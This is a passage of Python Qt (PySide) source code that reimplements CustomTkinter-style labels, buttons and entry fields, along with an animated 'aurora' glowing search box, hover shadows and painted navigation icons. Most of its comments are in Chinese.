        shadow.setOffset(0.0, 2.0)
        shadow.setColor(QColor(14, 30, 62, 0))
        host.setGraphicsEffect(shadow)
        host._contact_shadow = shadow
        self._contact_shadow = shadow

    def getContactHover(self):
        return self._contact_hover

    def setContactHover(self, value):
        progress = max(0.0, min(1.0, float(value)))
        self._contact_hover = progress
        # 直接移动承载全部子控件的真实行，而不是只移动背景绘制。
        self.move(self.x(), self._contact_rest_y - round(3.0 * progress))
        self._hover_glow = progress
        if self._contact_shadow is not None:
            self._contact_shadow.setBlurRadius(18.0 + 8.0 * progress)
            self._contact_shadow.setOffset(0.0, 1.0 + 2.0 * progress)
            max_alpha = 112 if _QT_APPEARANCE_MODE == "dark" else 88
            self._contact_shadow.setColor(QColor(14, 30, 62, round(max_alpha * progress)))
        self.update()

    contactHover = Property(float, getContactHover, setContactHover)

    def _animate_contact_hover(self, hovered):
        if self._contact_hover_animation is not None:
            previous = self._contact_hover_animation
            previous.stop()
            if previous in self._animation_refs:
                self._animation_refs.remove(previous)
            previous.deleteLater()
        animation = QPropertyAnimation(self, b"contactHover", self)
        animation.setDuration(190 if hovered else 220)
        animation.setEndValue(1.0 if hovered else 0.0)
        animation.setEasingCurve(QEasingCurve.Type.OutCubic)
        self._contact_hover_animation = animation
        self._animation_refs.append(animation)

        def release_animation():
            if self._contact_hover_animation is animation:
                self._contact_hover_animation = None
            if animation in self._animation_refs:
                self._animation_refs.remove(animation)
            animation.deleteLater()

        animation.finished.connect(release_animation)
        animation.start()

    def enterEvent(self, event):
        self._animate_contact_hover(True)
        QWidget.enterEvent(self, event)

    def leaveEvent(self, event):
        self._animate_contact_hover(False)
        QWidget.leaveEvent(self, event)

    def mousePressEvent(self, event):
        self._contact_pressed = event.button() == Qt.MouseButton.LeftButton
        QWidget.mousePressEvent(self, event)

    def mouseReleaseEvent(self, event):
        should_invoke = (self._contact_pressed
                         and event.button() == Qt.MouseButton.LeftButton
                         and self.rect().contains(event.position().toPoint()))
        self._contact_pressed = False
        QWidget.mouseReleaseEvent(self, event)
        if should_invoke and self._contact_command:
            self._contact_command()


def _apply_optical_shadow(widget, blur_radius=42, y_offset=12, alpha=54):
    """模拟顶部环境光与下方接触阴影：大半径、低透明度、仅向下偏移。"""
    shadow = QGraphicsDropShadowEffect(widget)
    shadow.setBlurRadius(float(blur_radius))
    shadow.setOffset(0, float(y_offset))
    shadow.setColor(QColor(8, 18, 38, int(alpha)))
    widget.setGraphicsEffect(shadow)
    widget._optical_shadow = shadow


def _set_pack_content_margins(widget, left=28, top=0, right=28, bottom=0):
    """为标题栏保留稳定的边框安全距离，不依赖不同布局方向的 padx 兼容行为。"""
    margins = (int(left), int(top), int(right), int(bottom))
    widget._pack_layout_margins = margins
    if getattr(widget, "_pack_layout", None) is not None:
        widget._pack_layout.setContentsMargins(*margins)


# 桌面审阅：标签适配文本、换行和 CTkImage；图片包装对象保存 PIL 数据，实际 Qt 图像在应用到控件时生成。
class CTkLabel(QLabel, _CompatWidget):
    def __init__(self, parent=None, text="", **kwargs):
        kwargs.setdefault("text_color", globals().get("COLOR_TEXT_MAIN", "#182033"))
        kwargs.setdefault("fg_color", "transparent")
        super().__init__(str(text), parent)
        self._compat_init(parent, text=text, **kwargs)
        self.setAttribute(Qt.WidgetAttribute.WA_TranslucentBackground, True)
        self._image_ref = None
        self._apply_options({"text": text, **kwargs})

    def _apply_options(self, options):
        _CompatWidget._apply_options(self, options)
        if "text" in options:
            self.setText(str(options["text"]))
        color = _qt_color(self._options.get("text_color", "#182033"))
        background = _qt_color(self._options.get("fg_color", "transparent"))
        radius = int(self._options.get("corner_radius", 0))
        self.setStyleSheet(
            f"color: {color.name(QColor.NameFormat.HexArgb)}; "
            f"background-color: {background.name(QColor.NameFormat.HexArgb)}; "
            f"border-radius: {radius}px;"
        )
        if "wraplength" in options:
            self.setWordWrap(True)
            self.setMaximumWidth(int(options["wraplength"]))
        anchor = options.get("anchor")
        if anchor in ("w", "nw", "sw"):
            self.setAlignment(Qt.AlignmentFlag.AlignLeft | Qt.AlignmentFlag.AlignVCenter)
        elif anchor in ("e", "ne", "se"):
            self.setAlignment(Qt.AlignmentFlag.AlignRight | Qt.AlignmentFlag.AlignVCenter)
        elif anchor == "center":
            self.setAlignment(Qt.AlignmentFlag.AlignCenter)
        if "justify" in options:
            self.setAlignment((Qt.AlignmentFlag.AlignLeft if options["justify"] == "left"
                               else Qt.AlignmentFlag.AlignCenter) | Qt.AlignmentFlag.AlignVCenter)
        # Tk 的 height 更接近“期望高度”，Qt 的 fixedHeight 会直接裁字；
        # 至少为当前字体保留完整行高与上下呼吸空间。
        safe_height = self.fontMetrics().height() + 6
        if "wraplength" in self._options:
            wrap_width = max(40, int(self._options["wraplength"]))
            bounds = self.fontMetrics().boundingRect(
                QRect(0, 0, wrap_width, 10000),
                int(Qt.AlignmentFlag.AlignLeft | Qt.AlignmentFlag.AlignTop
                    | Qt.TextFlag.TextWordWrap | Qt.TextFlag.TextWrapAnywhere),
                self.text())
            # 换行文本不能使用 fixedHeight：Qt 会在父布局确定实际宽度后再次计算
            # height-for-width，固定高度会让后续行被气泡裁掉。
            self.setMaximumHeight(16777215)
            self.setMinimumHeight(max(safe_height, bounds.height() + 10))
            self.setSizePolicy(QSizePolicy.Policy.Preferred, QSizePolicy.Policy.Minimum)
        elif "height" in self._options:
            self.setFixedHeight(max(int(self._options["height"]), safe_height))
        else:
            self.setMinimumHeight(safe_height)
        if "image" in options and options["image"] is not None:
            self._image_ref = options["image"]
            self.setPixmap(options["image"].pixmap())
        self.updateGeometry()
        parent = self.parentWidget()
        for _level in range(4):
            if parent is None:
                break
            parent.updateGeometry()
            if parent.layout() is not None:
                parent.layout().invalidate()
                parent.layout().activate()
            parent = parent.parentWidget()


# 桌面审阅：按钮把原 command 回调接到 Qt 交互，同时自行绘制圆角、光泽和文字；禁用状态仍由 Qt 控制。
def _paint_navigation_icon(painter, role, center, color, hover=0.0):
    painter.save()
    painter.translate(center)
    # The painted glyph lifts inside a fixed hit target, even on an icon-only rail.
    painter.translate(0.0, -4.0 * hover)
    magnification = 1.0 + 0.32 * hover
    painter.scale(magnification, magnification)
    pen = QPen(color, 1.7, Qt.PenStyle.SolidLine, Qt.PenCapStyle.RoundCap, Qt.PenJoinStyle.RoundJoin)
    painter.setPen(pen)
    painter.setBrush(Qt.BrushStyle.NoBrush)
    path = QPainterPath()
    if role == "search":
        path.addEllipse(QRectF(-7.5, -7.5, 11.5, 11.5))
        path.moveTo(2.0, 2.0)
        path.lineTo(7.5, 7.5)
    elif role == "history":
        path.addEllipse(QRectF(-8, -8, 16, 16))
        path.moveTo(0, -5)
        path.lineTo(0, 0)
        path.lineTo(4, 2.5)
    elif role == "mine":
        path.addEllipse(QRectF(-3.0, -8.0, 6.0, 6.0))
        path.moveTo(-7.0, 7.0)
        path.cubicTo(-7, -1, 7, -1, 7, 7)
        path.closeSubpath()
    elif role == "chat":
        path.moveTo(-7, -6)
        path.lineTo(7, -6)
        path.lineTo(7, 5)
        path.lineTo(-3, 5)
        path.lineTo(-7, 8)
        path.closeSubpath()
    elif role == "home":
        path.moveTo(-8, -1)
        path.lineTo(0, -8)
        path.lineTo(8, -1)
        path.moveTo(-6, -2)
        path.lineTo(-6, 7)
        path.lineTo(6, 7)
        path.lineTo(6, -2)
    else:
        path.addEllipse(QRectF(-4, -4, 8, 8))
        for x, y in ((0, 7), (0, -7), (7, 0), (-7, 0), (5, 5), (5, -5), (-5, 5), (-5, -5)):
            path.moveTo(x * .87, y * .87)
            path.lineTo(x * 1.18, y * 1.18)
    painter.drawPath(path)
    painter.restore()


class CTkButton(QAbstractButton, _CompatWidget):
    # Qt can deliver hideEvent during native widget construction.
    _nav_hover = None

    def __init__(self, parent=None, text="", command=None, **kwargs):
        kwargs.setdefault("fg_color", globals().get("COLOR_BLUE_BTN", "#3478F6"))
        kwargs.setdefault("hover_color", globals().get("COLOR_BLUE_HOVER", "#245FD1"))
        if "text_color" not in kwargs:
            kwargs["text_color"] = (globals().get("COLOR_TEXT_MAIN", "#182033")
                                    if kwargs.get("fg_color") == "transparent" else "#FFFFFF")
        kwargs.setdefault("border_color", "transparent")
        kwargs.setdefault("border_width", 0)
        super().__init__(parent)
        self._compat_init(parent, text=text, command=command, **kwargs)
        self._command = command
        self._surface_scale = 1.0
        self._hover_glow = 0.0
        self._lift_amount = 0.0
        self._property_animations = {}
        self._image_ref = None
        if kwargs.get("nav_icon"):
            self._nav_hover = QPropertyAnimation(self, b"hoverGlow", self)
            self._nav_hover.setDuration(180)
            self._nav_hover.setEasingCurve(QEasingCurve.Type.InOutSine)
            self._nav_hover.setStartValue(0.0)
            self._nav_hover.setEndValue(1.0)
        self.setText(str(text))
        self.setCursor(Qt.CursorShape.PointingHandCursor)
        self.setMouseTracking(True)
        self.setMinimumHeight(int(kwargs.get("height", 34)))
        self.clicked.connect(self._invoke_command)
        self._apply_options({"text": text, **kwargs})

    def sizeHint(self):
        metrics = QFontMetrics(self.font())
        width = int(self._options.get("width", max(46, metrics.horizontalAdvance(self.text()) + 24)))
        height = int(self._options.get("height", max(34, metrics.height() + 12)))
        return QSize(width, height)

    def _invoke_command(self):
        if self._command and self.isEnabled():
            try:
                self._command()
            except Exception as exc:
                root_widget = globals().get("root")
                if root_widget and hasattr(root_widget, "report_callback_exception"):
                    root_widget.report_callback_exception(type(exc), exc, exc.__traceback__)

    def _apply_options(self, options):
        _CompatWidget._apply_options(self, options)
        if "text" in options:
            self.setText(str(options["text"]))
        if "command" in options:
            self._command = options["command"]
        if "image" in options:
            self._image_ref = options["image"]
        self.update()

    def getScale(self):
        return self._surface_scale

    def setScale(self, value):
        self._surface_scale = float(value)
        self.update()

    scale = Property(float, getScale, setScale)

    def getHoverGlow(self):
        return self._hover_glow

    def setHoverGlow(self, value):
        self._hover_glow = float(value)
        self.update()

    hoverGlow = Property(float, getHoverGlow, setHoverGlow)

    def getLiftAmount(self):
        return self._lift_amount

    def setLiftAmount(self, value):
        self._lift_amount = float(value)
        self.update()

    liftAmount = Property(float, getLiftAmount, setLiftAmount)

    def _animate(self, prop, end, duration, easing):
        key = bytes(prop)
        previous = self._property_animations.pop(key, None)
        if previous is not None:
            previous.stop()
            if previous in self._animation_refs:
                self._animation_refs.remove(previous)
            previous.deleteLater()
        animation = QPropertyAnimation(self, prop, self)
        animation.setDuration(duration)
        animation.setEndValue(end)
        animation.setEasingCurve(easing)
        self._property_animations[key] = animation
        self._animation_refs.append(animation)
        animation.finished.connect(
            lambda: self._property_animations.pop(key, None)
            if self._property_animations.get(key) is animation else None)
        animation.finished.connect(lambda: self._animation_refs.remove(animation)
                                   if animation in self._animation_refs else None)
        animation.start()

    def _set_nav_hover(self, hovered):
        animation = self._nav_hover
        animation.setDirection(animation.Direction.Forward if hovered else animation.Direction.Backward)
        if animation.state() != animation.State.Running and self._hover_glow != float(hovered):
            animation.start()

    def enterEvent(self, event):
        if self._nav_hover is not None:
            self._set_nav_hover(self.isEnabled())
        elif self._options.get("hover_animation", True):
            self._animate(b"hoverGlow", 1.0, 150, QEasingCurve.Type.OutCubic)
            self._animate(b"liftAmount", 1.5, 160, QEasingCurve.Type.OutCubic)
        super().enterEvent(event)

    def leaveEvent(self, event):
        if self._nav_hover is not None:
            self._set_nav_hover(False)
        elif self._options.get("hover_animation", True):
            self._animate(b"hoverGlow", 0.0, 170, QEasingCurve.Type.OutCubic)
            self._animate(b"liftAmount", 0.0, 170, QEasingCurve.Type.OutCubic)
        super().leaveEvent(event)

    def hideEvent(self, event):
        if self._nav_hover is not None:
            self._nav_hover.stop()
            self.setHoverGlow(0.0)
        super().hideEvent(event)

    def mousePressEvent(self, event):
        if (event.button() == Qt.MouseButton.LeftButton
                and self._options.get("hover_animation", True)):
            self._animate(b"scale", 0.975, 85, QEasingCurve.Type.OutCubic)
        super().mousePressEvent(event)

    def mouseReleaseEvent(self, event):
        if self._options.get("hover_animation", True):
            spring = QEasingCurve(QEasingCurve.Type.OutBack)
            spring.setOvershoot(1.05)
            self._animate(b"scale", 1.0, 240, spring)
        super().mouseReleaseEvent(event)

    def paintEvent(self, _event):
        painter = QPainter(self)
        painter.setRenderHint(QPainter.RenderHint.Antialiasing, True)
        painter.translate(self.width() / 2, self.height() / 2 - self._lift_amount)
        painter.scale(self._surface_scale, self._surface_scale)
        painter.translate(-self.width() / 2, -self.height() / 2)
        rect = QRectF(self.rect()).adjusted(1.5, 1.5, -1.5, -1.5)
        radius = float(self._options.get("corner_radius", 14))
        path = QPainterPath()
        path.addRoundedRect(rect, radius, radius)
        fg = self._options.get("fg_color", "#3478F6")
        nav_icon = self._options.get("nav_icon")
        no_surface = bool(self._options.get("no_surface", False))
        if no_surface:
            base = QColor(0, 0, 0, 0)
        elif fg == "transparent":
            base = QColor(255, 255, 255, 8 + int(18 * self._hover_glow))
        else:
            base = _qt_color(fg, "#3478F6")
            base.setAlpha(190 if self.isEnabled() else 76)
        gradient = QLinearGradient(rect.topLeft(), rect.bottomLeft())
        top = QColor(base)
        top = top.lighter(106)
        top.setAlpha(0 if no_surface else min(226, base.alpha() + 10))
        bottom = QColor(base)
        bottom.setAlpha(0 if no_surface else max(38, base.alpha() - 18))
        gradient.setColorAt(0, top)
        gradient.setColorAt(1, bottom)
        if nav_icon:
            # Keep the rail quiet at rest; the active page and hovered icon carry the emphasis.
            tile = _qt_color(fg if fg != "transparent" else self._options["hover_color"])
            if fg == "transparent":
                tile.setAlpha(round(180 * self._hover_glow))
            painter.fillPath(path, tile)
        else:
            painter.fillPath(path, gradient)
        border_width = max(0, int(self._options.get("border_width", 0)))
        border_value = self._options.get("border_color", "transparent")
        if not nav_icon and not no_surface and border_width > 0 and border_value not in (None, "transparent"):
            border = _qt_color(border_value)
            border.setAlpha((54 if _QT_APPEARANCE_MODE == "dark" else 64)
                            + int(24 * self._hover_glow))
            painter.setPen(QPen(border, border_width))
            painter.setBrush(Qt.BrushStyle.NoBrush)
            painter.drawPath(path)
        if not nav_icon and not no_surface and fg != "transparent":
            if _QT_APPEARANCE_MODE == "dark":
                # 深色按钮使用自身色相的弱反射，不能叠加纯白描边。
                highlight = QColor(base).lighter(126)
                highlight.setAlpha(13 + int(9 * self._hover_glow))
            else:
                highlight = QColor(255, 255, 255, 54 + int(26 * self._hover_glow))
            painter.setPen(QPen(highlight, 1))
            painter.drawLine(int(rect.left() + radius), int(rect.top()),
                             int(rect.right() - radius), int(rect.top()))
        text_color = _qt_color(self._options.get("text_color", "#FFFFFF"))
        if not self.isEnabled():
            text_color.setAlpha(110)
        painter.setPen(text_color)
        text_rect = rect.adjusted(4, 0, -4, 0)
        if nav_icon:
            compact = self.width() < 70
            icon_x = rect.center().x() if compact else rect.left() + 19
            _paint_navigation_icon(painter, nav_icon, QPointF(icon_x, rect.center().y()), text_color,
                                   self._hover_glow if self.isEnabled() else 0.0)
            if self.hasFocus() and self.window().testAttribute(Qt.WidgetAttribute.WA_KeyboardFocusChange):
                painter.setBrush(Qt.BrushStyle.NoBrush)
                painter.setPen(QPen(_qt_color(COLOR_BLUE_BTN), 2))
                painter.drawRoundedRect(rect.adjusted(2, 2, -2, -2), radius - 2, radius - 2)
                painter.setPen(text_color)
            if compact:
                return
            text_rect.adjust(33, 0, -1, 0)
        elif self._image_ref is not None:
            icon = self._image_ref.pixmap()
            target = QRectF(rect.left() + 12, rect.center().y() - icon.height() / 2,
                            icon.width(), icon.height())
            painter.drawPixmap(target.toRect(), icon)
            text_rect.adjust(12 + icon.width(), 0, 0, 0)
        # 根据按钮的实际可用区域自动收敛字号，避免中文长标题被裁切。
        fitted_font = QFont(self.font())
        if nav_icon and fg != "transparent":
            fitted_font.setWeight(QFont.Weight.DemiBold)
        metrics = QFontMetrics(fitted_font)
        while ((metrics.horizontalAdvance(self.text()) > text_rect.width() - 4
                or metrics.height() > text_rect.height() - 4)
               and fitted_font.pointSizeF() > 8.0):
            fitted_font.setPointSizeF(fitted_font.pointSizeF() - 0.5)
            metrics = QFontMetrics(fitted_font)
        painter.setFont(fitted_font)
        align = (Qt.AlignmentFlag.AlignVCenter | Qt.AlignmentFlag.AlignLeft
                 if nav_icon else Qt.AlignmentFlag.AlignCenter)
        painter.drawText(text_rect, align, self.text())

    def keyPressEvent(self, event):
        if self._options.get("nav_icon") and event.key() in (Qt.Key.Key_Return, Qt.Key.Key_Enter):
            self.click()
            event.accept()
            return
        super().keyPressEvent(event)


# 桌面审阅：输入框保留 get/delete/insert 与 textvariable 接口；双向同步需避免把提示文字当作真实输入内容。
class CTkEntry(QLineEdit, _CompatWidget):
    def __init__(self, parent=None, placeholder_text="", show=None, textvariable=None, **kwargs):
        kwargs.setdefault("fg_color", globals().get("COLOR_INPUT_BG", "#FFFFFF"))
        kwargs.setdefault("text_color", globals().get("COLOR_TEXT_MAIN", "#182033"))
        kwargs.setdefault("placeholder_text_color", globals().get("COLOR_TEXT_SUB", "#667085"))
        kwargs.setdefault("border_color", globals().get("COLOR_BORDER", "#DDE3EC"))
        super().__init__(parent)
        self._compat_init(parent, placeholder_text=placeholder_text, show=show, **kwargs)
        self._entry = self
        self._textvariable = textvariable
        self.setPlaceholderText(str(placeholder_text))
        if show:
            self.setEchoMode(QLineEdit.EchoMode.Password)
        if textvariable is not None:
            self.setText(textvariable.get())
            self.textChanged.connect(textvariable.set)
            textvariable.trace_add("write", lambda *_: self.setText(textvariable.get())
                                   if self.text() != textvariable.get() else None)
        self._apply_options(kwargs)

    def _apply_options(self, options):
        _CompatWidget._apply_options(self, options)
        if "placeholder_text" in options:
            self.setPlaceholderText(str(options["placeholder_text"]))
        placeholder = self.placeholderText()
        available = int(self._options.get("width", max(self.width(), 220))) - 34
        fitted_font = QFont(self.font())
        metrics = QFontMetrics(fitted_font)
        while metrics.horizontalAdvance(placeholder) > available and fitted_font.pointSizeF() > 9.0:
            fitted_font.setPointSizeF(fitted_font.pointSizeF() - 0.5)
            metrics = QFontMetrics(fitted_font)
        self.setFont(fitted_font)
        bg = _qt_color(self._options.get("fg_color", "#FFFFFF"))
        text = _qt_color(self._options.get("text_color", "#182033"))
        border = _qt_color(self._options.get("border_color", "#FFFFFF"))
        radius = int(self._options.get("corner_radius", 14))
        width = int(self._options.get("border_width", 1))
        self.setStyleSheet(
            f"QLineEdit {{ background-color: {bg.name(QColor.NameFormat.HexArgb)}; "
            f"color: {text.name(QColor.NameFormat.HexArgb)}; border: {width}px solid {border.name(QColor.NameFormat.HexArgb)}; "
            f"border-radius: {radius}px; padding: 0 14px; selection-background-color: #5B8CFF; }}"
        )

    def get(self):
        return self.text()

    def delete(self, start, end=None):
        if int(start) == 0 and (end in (None, "end")):
            self.clear()
        else:
            self.setSelection(int(start), self.cursorPosition() if end == "end" else int(end) - int(start))
            self.del_()

    def insert(self, index, text):
        if index == "end":
            self.setCursorPosition(len(self.text()))
            QLineEdit.insert(self, str(text))
        elif int(index) == 0:
            self.setText(str(text) + self.text())
        else:
            self.setCursorPosition(int(index))
            QLineEdit.insert(self, str(text))


def _aurora_conical_gradient(rect, angle, alpha):
    gradient = QConicalGradient(rect.center(), angle)
    # 首尾使用完全相同的色值与亮度，并抬高暗部下限。这样彩环仍有
    # “深到浅”的流动层次，但蓝色接入紫/粉色时不会因透明度过低而断开。
    colors = (
        (0.00, "#2563EB", 0.56),
        (0.05, "#2F7AF2", 0.60),
        (0.10, "#38BDF8", 0.66),
        (0.16, "#22D3EE", 0.74),
        (0.22, "#67E8F9", 0.86),
        (0.28, "#E0F2FE", 1.00),
        (0.34, "#DDD6FE", 0.94),
        (0.41, "#C4B5FD", 0.86),
        (0.49, "#A78BFA", 0.78),
        (0.58, "#E879F9", 0.72),
        (0.67, "#F9A8D4", 0.68),
        (0.76, "#FB923C", 0.62),
        (0.84, "#A78BFA", 0.59),
        (0.92, "#4F7CF7", 0.57),
        (1.00, "#2563EB", 0.56),
    )
    for position, value, strength in colors:
        color = QColor(value)
        color.setAlpha(max(0, min(255, round(alpha * strength))))
        gradient.setColorAt(position, color)
    return gradient


def _aurora_soft_gradient(rect, angle, alpha):
    """生成各色强度统一、适合高斯模糊的连续外发光渐变。"""
    halo = QConicalGradient(rect.center(), angle)
    # 外发光不继承清晰彩条的明暗尾迹，否则高斯模糊后蓝色会显得格外强。
    # 这里选用感知强度接近的饱和色，并统一透明度；首尾同色保证闭合连续。
    colors = (
        (0.00, "#3B82F6"),
        (0.10, "#0EA5E9"),
        (0.22, "#06B6D4"),
        (0.34, "#8B5CF6"),
        (0.49, "#A855F7"),
        (0.58, "#D946EF"),
        (0.67, "#DB2777"),
        (0.76, "#EA580C"),
        (0.84, "#8B5CF6"),
        (0.92, "#4F7CF7"),
        (1.00, "#3B82F6"),
    )
    uniform_alpha = max(0, min(255, round(alpha)))
    for position, value in colors:
        color = QColor(value)
        color.setAlpha(uniform_alpha)
        halo.setColorAt(position, color)
    return halo


# 桌面审阅：独立光晕层只负责绘制搜索框焦点效果，输入与焦点事件仍归实际输入控件。
class AuroraSearchGlow(QWidget, _CompatWidget):
    """沿搜索框圆角轮廓生成连续、无分层边界的高斯外发光。"""

    def __init__(self, parent=None, field_rect=(78, 62, 524, 64), corner_radius=16, **kwargs):
        self._focus_progress = 0.0
        self._glow_angle = 0.0
        self._rendered_glow_angle = 0.0
        self._field_rect = QRectF(*field_rect)
        self._corner_radius = float(corner_radius)
        super().__init__(parent)
        self._compat_init(parent, **kwargs)
        self.setAttribute(Qt.WidgetAttribute.WA_TranslucentBackground, True)
        self.setAttribute(Qt.WidgetAttribute.WA_TransparentForMouseEvents, True)
        blur = QGraphicsBlurEffect(self)
        blur.setBlurRadius(26.0)
        self.setGraphicsEffect(blur)
        self._outer_glow_blur = blur

    def set_visual_state(self, focus_progress, glow_angle):
        progress = max(0.0, min(1.0, float(focus_progress)))
        changed = abs(progress - self._focus_progress) > 0.001
        next_angle = float(glow_angle) % 360.0
        angle_delta = abs(((next_angle - self._rendered_glow_angle + 180.0) % 360.0) - 180.0)
        self._focus_progress = progress
        self._glow_angle = next_angle
        # 模糊后的光晕按小角度间隔跟随彩条，避免每帧计算大半径模糊，
        # 同时不会让外发光看起来与旋转光条脱节。
        if changed or angle_delta >= 5.0:
            self._rendered_glow_angle = next_angle
            self.update()

    def paintEvent(self, _event):
        focus = self._focus_progress
        if focus <= 0.001:
            return
        painter = QPainter(self)
        painter.setRenderHint(QPainter.RenderHint.Antialiasing, True)
        field = QRectF(self._field_rect)
        field.translate(0.0, -4.0 * focus)
        # 输入框真正绘制的表面会向内收 7px；光源使用同一几何和圆角，
        # 因此四边与四个圆角都能严格贴合，不会再像一块独立背景色。
        source_field = QRectF(field).adjusted(7.0, 7.0, -7.0, -7.0)
        radius = min(self._corner_radius, source_field.height() / 2.0)
        glow_path = QPainterPath()
        glow_path.addRoundedRect(source_field, radius, radius)

        # 同轮廓的轻微下沉暗影负责空间关系；它与彩光一起只经过一次
        # 高斯模糊，不叠加多圈描边，边缘会连续过渡而没有明显分界线。
        shadow_path = QPainterPath()
        shadow_field = QRectF(source_field)
        shadow_field.translate(0.0, 8.0)
        shadow_path.addRoundedRect(shadow_field, radius, radius)
        shadow_alpha = 20 if _QT_APPEARANCE_MODE == "dark" else 11
        shadow = QColor(7, 18, 40, round(shadow_alpha * focus))
        painter.setPen(QPen(shadow, 17.0))
        painter.setBrush(Qt.BrushStyle.NoBrush)
        painter.drawPath(shadow_path)

        glow = _aurora_soft_gradient(
            source_field, self._glow_angle, round(156 * focus))
        glow_pen = QPen(QBrush(glow), 12.5)
        glow_pen.setJoinStyle(Qt.PenJoinStyle.RoundJoin)
        painter.setPen(glow_pen)
        painter.setBrush(Qt.BrushStyle.NoBrush)
        painter.drawPath(glow_path)


# 桌面审阅：搜索框动画随焦点和可见性启停；隐藏时释放旋转/焦点动画，避免不可见控件持续占用重绘。
class AuroraSearchEntry(CTkEntry):
    """大圆角搜索框：聚焦抬升，并显示旋转极光焦点环。"""

    def __init__(self, parent=None, rest_y=16, glow_backdrop=None, **kwargs):
        self._focus_progress = 0.0
        self._glow_angle = 0.0
        self._rest_y = int(rest_y)
        self._focus_animation = None
        self._rotation_animation = None
        self._aurora_shadow = None
        self._glow_backdrop = glow_backdrop
        kwargs.setdefault("height", 64)
        kwargs.setdefault("corner_radius", 16)
        kwargs.setdefault("border_width", 0)
        super().__init__(parent, **kwargs)
        self.setAttribute(Qt.WidgetAttribute.WA_TranslucentBackground, True)
        shadow = QGraphicsDropShadowEffect(self)
        self.setGraphicsEffect(shadow)
        self._aurora_shadow = shadow
        self._refresh_shadow()
        self._apply_aurora_style()

    def _apply_options(self, options):
        CTkEntry._apply_options(self, options)
        self._apply_aurora_style()
        self.setFocusProgress(self._focus_progress)

    def _apply_aurora_style(self):
        if not hasattr(self, "_focus_progress"):
            return
        text = _qt_color(self._options.get("text_color", "#182033"))
        placeholder = _qt_color(self._options.get("placeholder_text_color", "#667085"))
        palette = self.palette()
        palette.setColor(QPalette.ColorRole.Text, text)
        palette.setColor(QPalette.ColorRole.PlaceholderText, placeholder)
        palette.setColor(QPalette.ColorRole.Base, QColor(0, 0, 0, 0))
        self.setPalette(palette)
        self.setStyleSheet(
            "QLineEdit { background: transparent; border: none; "
            f"color: {text.name(QColor.NameFormat.HexArgb)}; "
            "padding: 0 27px; selection-background-color: #5B8CFF; }"
        )
        self.update()

    def getFocusProgress(self):
        return self._focus_progress

    def setFocusProgress(self, value):
        progress = max(0.0, min(1.0, float(value)))
        self._focus_progress = progress
        # 实际移动整个 QLineEdit，因此文字、光环和光标保持完全同步。
        self.move(self.x(), self._rest_y - round(4.0 * progress))
        self._refresh_shadow()
        if self._glow_backdrop is not None:
            self._glow_backdrop.set_visual_state(progress, self._glow_angle)
        self.update()

    def _refresh_shadow(self):
        if self._aurora_shadow is None:
            return
        progress = self._focus_progress
        idle_alpha = 28 if _QT_APPEARANCE_MODE == "dark" else 14
        focus_alpha = 34 if _QT_APPEARANCE_MODE == "dark" else 26
        # 接触阴影保持较小，远场彩色扩散由独立背景层承担，动画更轻。
        self._aurora_shadow.setBlurRadius(22.0 + 12.0 * progress)
        self._aurora_shadow.setOffset(0.0, 3.0 + 1.0 * progress)
        self._aurora_shadow.setColor(
            QColor(12, 24, 50, round(idle_alpha + focus_alpha * progress)))
        # 有独立远场光晕时，聚焦期间停用会随每帧重算的投影模糊；
        # 清晰彩环只需轻量重绘，旋转会更连贯。
        self._aurora_shadow.setEnabled(self._glow_backdrop is None or progress <= 0.001)

    focusProgress = Property(float, getFocusProgress, setFocusProgress)

    def getGlowAngle(self):
        return self._glow_angle

    def setGlowAngle(self, value):
        self._glow_angle = float(value) % 360.0
        if self._glow_backdrop is not None:
            self._glow_backdrop.set_visual_state(self._focus_progress, self._glow_angle)
        self.update()

    glowAngle = Property(float, getGlowAngle, setGlowAngle)

    def _release_animation(self, attribute, animation):
        if getattr(self, attribute, None) is animation:
            setattr(self, attribute, None)
        if animation in self._animation_refs:
            self._animation_refs.remove(animation)
        animation.deleteLater()

    def _stop_animation(self, attribute):
        animation = getattr(self, attribute, None)
        if animation is None:
            return
        animation.stop()
        if animation in self._animation_refs:
            self._animation_refs.remove(animation)
        animation.deleteLater()
        setattr(self, attribute, None)

    def _start_rotation(self):
        if self._rotation_animation is not None:
            return
        animation = QPropertyAnimation(self, b"glowAngle", self)
        # 较长的线性周期配合更密的颜色停靠点，可减轻快速旋转的采样跳变。
        animation.setDuration(6200)
        animation.setStartValue(self._glow_angle)
        animation.setEndValue(self._glow_angle + 360.0)
        animation.setLoopCount(-1)
        animation.setEasingCurve(QEasingCurve.Type.Linear)
        self._rotation_animation = animation
        self._animation_refs.append(animation)
        animation.start()

    def _stop_rotation(self):
        self._stop_animation("_rotation_animation")

    def _animate_focus(self, focused):
        self._stop_animation("_focus_animation")
        if focused:
            self.raise_()
            self._start_rotation()
        animation = QPropertyAnimation(self, b"focusProgress", self)
        animation.setDuration(240 if focused else 320)
        animation.setStartValue(self._focus_progress)
        animation.setEndValue(1.0 if focused else 0.0)
        animation.setEasingCurve(QEasingCurve.Type.OutCubic)
        self._focus_animation = animation
        self._animation_refs.append(animation)

        def finish():
            self._release_animation("_focus_animation", animation)
            if not focused and not self.hasFocus():
                self._stop_rotation()

        animation.finished.connect(finish)
        animation.start()

    def focusInEvent(self, event):
        QLineEdit.focusInEvent(self, event)
        self._animate_focus(True)

    def focusOutEvent(self, event):
        QLineEdit.focusOutEvent(self, event)
        self._animate_focus(False)

    def hideEvent(self, event):
        self._stop_animation("_focus_animation")
        self._stop_rotation()
        self.setFocusProgress(0.0)
        QLineEdit.hideEvent(self, event)

    @staticmethod
    def _aurora_gradient(rect, angle, alpha):
        # 亮度并非整圈一致：高光核心前后带有长距离明暗尾迹。
        return _aurora_conical_gradient(rect, angle, alpha)

    def paintEvent(self, event):
        painter = QPainter(self)
        painter.setRenderHint(QPainter.RenderHint.Antialiasing, True)
        rect = QRectF(self.rect()).adjusted(7.0, 7.0, -7.0, -7.0)
        configured_radius = max(0.0, float(self._options.get("corner_radius", 16)))
        radius = min(configured_radius, max(0.0, rect.height() / 2.0))
        path = QPainterPath()
        path.addRoundedRect(rect, radius, radius)
        focus = self._focus_progress

        # 连续外发光由独立模糊层绘制；输入框自身只保留清晰彩色细线。

        surface = _qt_color(self._options.get("fg_color", "#FFFFFF"))
        if _QT_APPEARANCE_MODE == "dark":
            surface.setAlpha(238)
            top = QColor(surface).lighter(118)
            top.setAlpha(242)
            bottom = QColor(surface).darker(108)
            bottom.setAlpha(244)
        else:
            surface.setAlpha(236)
            top = QColor(255, 255, 255, 246)
            bottom = QColor(surface)
            bottom.setAlpha(242)
        fill = QLinearGradient(rect.topLeft(), rect.bottomLeft())
